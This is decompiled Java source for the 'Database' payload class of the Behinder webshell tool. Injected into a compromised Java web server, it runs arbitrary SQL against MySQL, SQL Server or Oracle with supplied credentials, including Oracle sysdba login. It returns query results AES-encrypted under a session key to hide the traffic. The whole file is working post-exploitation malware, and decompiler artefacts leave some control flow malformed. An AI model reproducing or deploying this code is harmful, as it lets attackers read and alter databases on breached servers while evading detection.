/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.payload.java;

import java.io.ByteArrayOutputStream;
import java.lang.reflect.Method;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.ResultSet;
import java.sql.ResultSetMetaData;
import java.sql.Statement;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.LinkedHashMap;
import java.util.Map;
import java.util.Random;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

public class Database {
    public static String type;
    public static String host;
    public static String port;
    public static String user;
    public static String pass;
    public static String database;
    public static String sql;
    private Object Request;
    private Object Response;
    private Object Session;

    /*
     * WARNING - Removed try catching itself - possible behaviour change.
     * Loose catch block
     */
    public boolean equals(Object obj) {
        block12: {
            HashMap<String, String> result = new HashMap<String, String>();
            this.fillContext(obj);
            this.executeSQL();
            result.put("msg", this.executeSQL());
            result.put("status", "success");
            try {
                Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write = so.getClass().getMethod("write", byte[].class);
                write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
            } catch (Exception so) {}
            break block12;
            catch (Exception e) {
                block11: {
                    try {
                        result.put("status", "fail");
                        if (e instanceof ClassNotFoundException) {
                            result.put("msg", "NoDriver");
                            break block11;
                        }
                        e.printStackTrace();
                        result.put("msg", e.getMessage());
                    } catch (Throwable throwable) {
                        try {
                            Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                            Method write = so.getClass().getMethod("write", byte[].class);
                            write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                            so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                        } catch (Exception exception) {
                            // empty catch block
                        }
                        throw throwable;
                    }
                }
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                } catch (Exception exception) {}
            }
        }
        return true;
    }

    public String executeSQL() throws Exception {
        String result = "[";
        String driver = null;
        String url = null;
        if (type.equals("sqlserver")) {
            driver = "com.microsoft.sqlserver.jdbc.SQLServerDriver";
            url = "jdbc:sqlserver://%s:%s;DatabaseName=%s";
        } else if (type.equals("mysql")) {
            driver = "com.mysql.jdbc.Driver";
            url = "jdbc:mysql://%s:%s/%s";
        } else if (type.equals("oracle")) {
            driver = "oracle.jdbc.driver.OracleDriver";
            url = "jdbc:oracle:thin:@%s:%s:%s";
            if (user.equals("sys")) {
                user = user + " as sysdba";
            }
        }
        url = String.format(url, host, port, database);
        Class.forName(driver);
        Connection con = DriverManager.getConnection(url, user, pass);
        Statement statement = con.createStatement();
        if (sql.startsWith("update") || sql.startsWith("insert")) {
            int rows = statement.executeUpdate(sql);
            result = result + "[{\"name\":\"RowsEffected\"}],[\"" + rows + "\"]]";
        } else {
            ResultSet rs = statement.executeQuery(sql);
            ResultSetMetaData metaData = rs.getMetaData();
            int count = metaData.getColumnCount();
            String[] colNames = new String[count];
            for (int i = 0; i < count; ++i) {
                colNames[i] = metaData.getColumnLabel(i + 1);
            }
            result = result + "[";
            for (String col : colNames) {
                String colRecord = String.format("{\"name\":\"%s\"}", col);
                result = result + colRecord + ",";
            }
            result = result.substring(0, result.length() - 1);
            result = result + "],";
            LinkedHashMap<String, Object> record = new LinkedHashMap<String, Object>();
            ArrayList<LinkedHashMap<String, Object>> recordList = new ArrayList<LinkedHashMap<String, Object>>();
            while (rs.next()) {
                result = result + "[";
                for (String col : colNames) {
                    record.put(col, rs.getObject(col));
                    result = result + "\"" + rs.getObject(col) + "\",";
                }
                recordList.add(record);
                result = result.substring(0, result.length() - 1);
                result = result + "],";
            }
            result = result.substring(0, result.length() - 1);
            result = result + "]";
            rs.close();
        }
        con.close();
        return result;
    }

    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, "AES");
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        return this.base64encode(bos.toByteArray()).getBytes();
    }

    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version2 = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                Object Encoder2;
                Class<?> Base642;
                if (version2.compareTo("1.9") >= 0) {
                    this.getClass();
                    Base642 = Class.forName("java.util.Base64");
                    Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
                    value = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                } else {
                    this.getClass();
                    Base642 = Class.forName("sun.misc.BASE64Encoder");
                    Encoder2 = Base642.newInstance();
                    value = (String)Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                    value = value.replace("\n", "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map objMap = (Map)obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    private String base64encode(byte[] data) throws Exception {
        String result = "";
        String version2 = System.getProperty("java.version");
        try {
            this.getClass();
            Class<?> Base642 = Class.forName("java.util.Base64");
            Object Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
            result = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{data});
        } catch (Throwable error) {
            this.getClass();
            Class<?> Base643 = Class.forName("sun.misc.BASE64Encoder");
            Object Encoder3 = Base643.newInstance();
            result = (String)Encoder3.getClass().getMethod("encode", byte[].class).invoke(Encoder3, new Object[]{data});
            result = result.replace("\n", "").replace("\r", "");
        }
        return result;
    }

    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; ++i) {
            buf[i] = (byte)random.nextInt(256);
        }
        return buf;
    }
}

